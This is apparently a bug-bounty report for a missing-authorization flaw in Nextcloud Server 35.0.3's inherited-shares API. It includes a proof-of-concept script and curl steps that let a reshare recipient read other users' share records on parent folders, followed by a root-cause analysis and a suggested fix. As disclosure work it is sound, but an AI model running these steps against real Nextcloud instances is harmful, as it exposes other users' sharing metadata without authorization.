# Nextcloud Server 35.0.3: missing authorization in `/shares/inherited`

A user who was given a reshare-capable share on `/A/C` can read the share records that exist
on `/A`, even though the same user gets 404 from `GET /shares?path=/A`.

Metadata only: no file contents, no link tokens, no write primitive.

## Run it

```bash
git clone https://github.com/ZSH402/HackerOne-submission-Nextcloud-server
cd HackerOne-submission-Nextcloud-server
bash poc.sh
```

Takes about two minutes. The script starts a throwaway `nextcloud:apache` container on port
18099, installs sqlite, creates four accounts, builds the folder structure, creates both
shares, then prints every request next to its real response. The container is removed on
exit. Docker is the only requirement.

## Or by hand

`$B` is your instance base URL. Accounts: `alice`, `bob`, `carol`, `dave`, password
`Pass-<name>-123!`.

```bash
# 1. alice creates the folders
curl -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A"
curl -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A/C"

# 2. alice shares /A/C with bob, granting reshare (17 = READ|SHARE)
curl -u 'alice:Pass-alice-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A/C&shareType=0&shareWith=bob&permissions=17'

# 3. alice shares /A with carol. This is the record that leaks.
curl -u 'alice:Pass-alice-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-budget'

# 4. bob cannot list /A          -> 404
curl -u 'bob:Pass-bob-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares?path=/A"

# 5. but inherited on /C returns carol's share on /A   -> 200
curl -u 'bob:Pass-bob-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"
```

Step 5 returns `share_with: carol`, `note: MARKER-Q3-budget`, `file_target: /A`,
`storage_id: home::alice`, `token: null`.

## Evidence

| File | Shows |
|---|---|
| `evidence/1-bob-cannot-list-A.png` | step 4, the 404 |
| `evidence/2-bob-reads-carol-share.png` | step 5, carol's record |
| `evidence/3-cache-ruled-out.png` | share deleted returns empty, recreated returns the new note |
| `evidence/4-link-share-token-null.png` | link share visible, `token`/`url`/`password` null |

Each screenshot shows the command and the raw response in the same frame.

## Root cause

`getInheritedShares()` at `apps/files_sharing/lib/Controller/ShareAPIController.php:1127`
walks the ancestor chain and calls `getFormattedShares($owner, $node, false, true)` at line
1181, so the walk runs as the real owner with `reShares = true`. Line 1139 only checks that
the caller holds `PERMISSION_SHARE` on the requested node.

In `lib/private/Share20/DefaultShareProvider.php`, the uid constraint is added under two
conditions: `$reshares === false` (line 739), or `$reshares === true` and `$node === null`
(line 742). This call satisfies neither, so the query is filtered by `file_source` alone
(line 754) and returns every share on that ancestor.

`canAccessShare()` (line 1493) is called from lines 503, 547, 850, 1254, 1466 and 2151.
`getInheritedShares` is the only share read path in the controller that never calls it.

Line numbers are from the files inside the official `nextcloud:apache` image, identical to
the 35.0.3 tag.

## Fix

In the loop at line 1181, skip entries where `canAccessShare()` returns false. That is what
the other six paths already do.
